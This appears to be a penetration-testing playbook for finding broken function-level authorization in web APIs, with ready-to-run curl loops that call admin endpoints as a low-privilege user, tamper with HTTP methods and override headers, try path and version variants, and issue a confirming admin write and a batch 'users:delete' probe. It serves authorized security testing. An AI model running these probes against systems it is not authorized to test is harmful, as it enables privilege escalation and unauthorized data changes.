---
name: vuln-bfla
description: "Test function-level authorization: call admin-scoped operations as a low-privilege user, tamper with HTTP methods and method-override headers, and probe path and version confusion. Distinguishes a missing function check from a missing object check. Triggers: 'bfla', 'function level authorization', 'admin endpoint', 'method tampering', 'verb tampering', 'x-http-method-override', 'privilege escalation api', 'api5', 'broken function level authorization', 'vuln-bfla'."
attack: [T1190]
cwe: [CWE-285, CWE-862]
wstg: [WSTG-ATHZ-02]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Function-Level Authorization

The operation exists whether or not your role is allowed to call it. This playbook proves which
operations answer to a low-privilege credential, which answer only when the HTTP method changes, and
which answer only behind a version path.

This is OWASP API5. Object-level checks (whose record you may touch) are `vuln-idor`; property-level
binding is `vuln-mass-assignment`.

## Preconditions

- Engagement initialized via `engagement-start`; API host in `scope.txt`
- Operation inventory from `vuln-api-spec`, or a hand-built list of endpoints including admin-scoped
  ones discovered in JS bundles and documentation
- A low-privilege credential, and an admin credential only if the engagement supplies one for
  comparison
- Session variables: create `/workspace/.secrets.env` once. Every command below sources it, so
  tokens stay out of the command lines and out of the evidence.
- `engagement-conventions` read — marker is `pwned-<engagement_id>`

```bash
docker exec kratos-tools bash -lc 'umask 077; printf "TOKEN=%s\nLOW_TOKEN=%s\nADMIN_TOKEN=%s\n" "PASTE_LOW_PRIV_TOKEN" "PASTE_LOW_PRIV_TOKEN" "PASTE_ADMIN_TOKEN" > /workspace/.secrets.env'
```

## Phases

### Phase 1 — Separate admin-scoped operations from the rest

Name the operations that should require a higher role. Sources: the spec's role annotations, admin
paths in the UI, endpoint names in JS bundles, and the ones `vuln-api-spec` flagged.

```bash
docker exec kratos-tools bash -lc 'grep -Eo "/(api|v[0-9]+)?/?(admin|internal|manage|staff|root)[A-Za-z0-9/_-]*" /workspace/logs/recon-web/js-inventory.txt 2>/dev/null | sort -u | tee /workspace/logs/vuln-bfla/admin-candidates.txt'
```

Record the expected role per operation. Without that expectation you cannot call a `200` a defect.

### Phase 2 — Read-only access as low privilege

Start with what leaks rather than what changes: `GET` on admin operations as the low-privilege user.
This is the cheapest proof and the least destructive.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; while read -r p; do code=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $LOW_TOKEN" "https://TARGET$p"); echo "$code $p"; done < /workspace/logs/vuln-bfla/admin-candidates.txt | sort | tee /workspace/logs/vuln-bfla/lowpriv-get.txt'
```

`200` with data is the finding. `403` is correct behaviour — record it and move on. Be precise about
the difference between `200` with an empty array and `200` with records.

### Phase 3 — Method tampering

Authorization implemented per route-and-method is a common gap: the guard sits on `POST /admin/x` but
not on `PUT /admin/x`.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; for m in GET POST PUT PATCH DELETE OPTIONS HEAD; do code=$(curl -s -o /dev/null -w "%{http_code}" -X "$m" -H "Authorization: Bearer $LOW_TOKEN" -H "Content-Type: application/json" -d "{}" "https://TARGET/api/v1/admin/settings"); echo "$m $code"; done | tee /workspace/logs/vuln-bfla/methods.txt'
```

`OPTIONS` is safe and often reveals allowed methods the UI never calls. For state-changing verbs, send
an empty or marker body and stop at the first `2xx`.

### Phase 4 — Method override headers

Frameworks honour override headers before routing. If the guard is applied at the routing layer and
the override is read after it, the guard is bypassed.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; for h in "X-HTTP-Method-Override: PUT" "X-HTTP-Method-Override: DELETE" "X-Method-Override: PUT"; do code=$(curl -s -o /dev/null -w "%{http_code}" -X POST -H "Authorization: Bearer $LOW_TOKEN" -H "$h" -H "Content-Type: application/json" -d "{}" "https://TARGET/api/v1/admin/settings"); echo "$h -> $code"; done | tee /workspace/logs/vuln-bfla/override.txt'
```

The query-parameter form is worth one request too, where the framework supports it:
`POST /api/v1/admin/settings?_method=PUT`.

### Phase 5 — Path and version confusion

Routers in front of an authorization layer normalise differently. Test the variants that reach the
same handler.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; for p in "/api/v1/admin/settings" "/api/v1/admin/settings/" "//api/v1/admin/settings" "/api/v1/Admin/settings" "/api/v2/admin/settings" "/api/v1/../v1/admin/settings"; do code=$(curl -s -o /dev/null -w "%{http_code}" --path-as-is -H "Authorization: Bearer $LOW_TOKEN" "https://TARGET$p"); echo "$code $p"; done | tee /workspace/logs/vuln-bfla/paths.txt'
```

Trailing slash, duplicate slash, case, and version swaps are the four that pay. A `200` on a variant
whose clean form returned `403` is the finding.

**Batch / bulk injection** is a fifth vector: an allowed bulk operation that accepts arbitrary ids
or action names can run an admin action without ever touching the admin path. Try
`POST /api/batch` with `{"action":"users:delete","ids":["<second controlled account id>"]}`, or
append an admin object id to `ids[]` on a user-level bulk endpoint. Use a second controlled account
as the target and note the blast radius for writes.

### Phase 6 — Confirm the capability without abusing it

Prove the low-privilege credential can reach the operation, then stop. Where a state change is needed
to prove it, do it on a disposable object you own, with a marker value, and reverse it.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -X PUT -H "Authorization: Bearer $LOW_TOKEN" -H "Content-Type: application/json" -d "{\"displayName\":\"pwned-ENGID\"}" "https://TARGET/api/v1/admin/users/USER_ID" | tee /workspace/logs/vuln-bfla/confirm.txt'
```

Record the original value before the write and restore it after. A function-level gap proven by
reading is stronger than one proven by mutating, because it needs no rollback.

### Phase 7 — Classify what you found

- Function-level: the low-privilege user reached an operation reserved for another role
- Object-level: the operation was allowed, but the object belonged to someone else → `vuln-idor`
- Property-level: the operation was allowed and the field bound → `vuln-mass-assignment`

Mixed findings happen; record each one under its own class rather than collapsing them.

## Expected output

- Admin-scoped operations reachable with the low-privilege credential, with status codes
- Which method or path variant changed the answer, and the baseline it changed from
- Whether the gap is read (data returned) or write (state changed)
- Confirmation that any state change was reversed

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-bfla-<operation>-<variant>/`:

- `request.txt` / `response.txt` — the low-privilege request and the response proving reach
- `lowpriv-get.txt`, `methods.txt`, `override.txt`, `paths.txt`, `confirm.txt`
- `README.md` — the operation's expected role, the credential used, and the baseline comparison

Append findings with class `vuln-bfla`. Quote the operation and the variant in the title so the
remediation is unambiguous.

## PoC

**Reach, not damage.**

- The same operation, called with the low-privilege credential, returning data an admin view owns
- Or a method/path variant returning `2xx` where the canonical form returned `403`
- Where a write was required: a marker value on a disposable object, restored

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Write access to admin-scoped operations | `post-exploit` / owning playbook | in scope; blast radius and rollback recorded |
| Object-level gap behind an allowed function | `vuln-idor` | in scope; two controlled accounts |
| Bound privileged field | `vuln-mass-assignment` | in scope; own-account objects |
| Business flow reachable through the gap | `vuln-business-logic` | in scope |

## Next phase

- → `vuln-idor` when the allowed function touches another user's object
- → `vuln-mass-assignment` when the body carries privileged fields
- → `report-generation` when the operation matrix is complete

## Definition of done

- [ ] Admin-scoped operation status matrix plus method/version/batch/alternate-path probes as low-priv with evidence; confirmed 200 filed.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Writes need blast radius; responses may reflect caching/LB behaviour; distinguish function-level from object-level; roles are client-defined.

## References

- OWASP API Security Top 10 — API5: https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- OWASP WSTG — Testing for bypassing authorization schema: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — Access control vulnerabilities: https://portswigger.net/web-security/access-control
